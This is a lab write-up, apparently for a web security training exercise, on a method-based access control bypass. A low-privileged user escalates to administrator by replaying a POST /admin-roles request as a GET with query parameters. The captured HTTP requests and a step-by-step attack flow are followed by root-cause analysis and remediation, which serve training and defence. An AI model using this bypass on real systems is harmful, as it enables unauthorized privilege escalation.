# Lab: Method-based Access Control Can Be Circumvented

**Difficulty:** Practitioner  
**Vulnerability:** Broken Access Control — Method-based Access Control Bypass  
**Status:** Solved

## 1. Vulnerability Overview

This lab demonstrates a method-based access control vulnerability where the application enforces authorization inconsistently depending on the HTTP method used.

The administrative functionality for promoting or demoting users is available through the `/admin-roles` endpoint.

An administrator can perform this action using a `POST` request. However, the application also accepts the same operation through a `GET` request without properly enforcing the administrator-only authorization requirement.

As a result, an authenticated low-privileged user can change their own role to administrator by modifying the HTTP method and moving the request parameters into the URL query string.

## 2. Source & Endpoint Identification

First, I logged in using the administrator credentials:

```text
administrator:admin
```

After accessing the admin panel, I inspected the user role management functionality.

When attempting to upgrade Carlos's role, I captured the following request in Caido:

**Original administrator request:**

```http
POST /admin-roles HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<ADMIN-SESSION>

username=carlos&action=upgrade
```

Important observations:

- Endpoint: `/admin-roles`
- HTTP method: `POST`
- `username`: Specifies the target account.
- `action`: Specifies the operation (`upgrade` or `downgrade`).

This revealed the endpoint responsible for modifying user roles.

## 3. Exploitation — Method-based Access Control Bypass

### Step 1: Authenticate as a normal user

I logged out of the administrator account and authenticated using:

```text
Username: wiener
Password: peter
```

I captured a request from my own account to obtain the session cookie associated with the low-privileged user.

### Step 2: Modify the request

Using the administrator's original request as a reference, I identified that the role management operation used the `/admin-roles` endpoint with two parameters.

I then modified my authenticated request.

**Modified request:**

```http
GET /admin-roles?username=wiener&action=upgrade HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER-SESSION>
```

The important modifications were:

1. Changed the HTTP method from `POST` to `GET`.
2. Moved `username` and `action` from the request body into the URL query string.
3. Used my own `wiener` session cookie instead of the administrator's session.

I sent this request through Caido Repeater.

### Step 3: Analyze the response

The server returned:

```http
HTTP/1.1 302 Found
Location: /admin
```

The application redirected me to the admin panel.

A redirect alone does not conclusively prove privilege escalation, so I followed the redirect to verify the actual access.

### Step 4: Verify administrator privileges

I sent the following request using the same Wiener session:

```http
GET /admin HTTP/1.1
Host: <LAB-HOST>
Cookie: session=<WIENER-SESSION>
```

The server responded with:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

More importantly, the returned HTML contained:

```html
<option value='carlos'>carlos (NORMAL)</option>
<option value='administrator'>administrator (ADMIN)</option>
<option value='wiener'>wiener (ADMIN)</option>
```

This confirmed that the `wiener` account had successfully been promoted to administrator.

**The lab was solved.**

## 4. Root Cause Analysis

The root cause is inconsistent server-side authorization enforcement across HTTP methods.

The application appears to enforce the administrator authorization requirement for the intended `POST` operation but fails to apply the same authorization check when the operation is submitted using `GET`.

Conceptually, the application may behave like this:

```text
POST /admin-roles
    → Check administrator privileges
    → Execute role modification

GET /admin-roles
    → Authorization check missing or insufficient
    → Execute role modification
```

This allows a normal authenticated user to bypass the intended access control by changing the HTTP method.

The problem is not simply that the application accepts GET requests. The actual vulnerability is that a sensitive administrative operation can be executed through an HTTP method that does not receive the required authorization enforcement.

## 5. Payload Breakdown

| Component | Purpose |
|---|---|
| `GET` | Changes the original HTTP method |
| `/admin-roles` | Administrative role management endpoint |
| `username=wiener` | Selects the attacker's own account |
| `action=upgrade` | Requests administrator privilege |
| Wiener session cookie | Authenticates the request as a normal user |

## 6. Attack Flow

1. Authenticate as an administrator and inspect the role management functionality.
2. Capture the original `POST /admin-roles` request.
3. Identify the endpoint and request parameters.
4. Authenticate as a normal user.
5. Obtain the normal user's session cookie.
6. Change the request method from `POST` to `GET`.
7. Move the original body parameters into the URL query string.
8. Submit the request using the normal user's session.
9. Follow the redirect to `/admin`.
10. Verify that the normal user's account now has administrator privileges.

## 7. Impact

An authenticated normal user can potentially escalate their privileges to administrator without possessing administrator credentials.

Depending on the application's administrative functionality, this could allow an attacker to:

- Access restricted administrative functionality.
- Promote or demote other user accounts.
- Modify user roles and permissions.
- Access administrative data and perform privileged operations.

This represents a vertical privilege escalation vulnerability.

## 8. Remediation

- Enforce server-side authorization checks for every sensitive endpoint, regardless of the HTTP method.
- Verify the authenticated user's permissions before executing administrative operations.
- Use centralized authorization middleware or policies to avoid inconsistent checks between request handlers.
- Restrict endpoints to their intended HTTP methods and return `405 Method Not Allowed` for unsupported methods.
- Never rely on the HTTP method alone as an authorization control.
- Ensure that changing the request method or parameter location cannot bypass authorization requirements.

## 9. Key Learning Points

- HTTP method changes can expose inconsistent access control enforcement.
- An endpoint must enforce authorization independently of the HTTP method.
- Administrative endpoints should be tested with the current low-privileged user's session.
- When testing access control, replay sensitive requests after changing the method and moving parameters between the request body and query string.
- A `302` redirect does not independently prove privilege escalation; verify the resulting privileges by accessing the restricted functionality.
- A successful HTTP response does not necessarily mean the intended operation was authorized. Always verify the actual security impact.
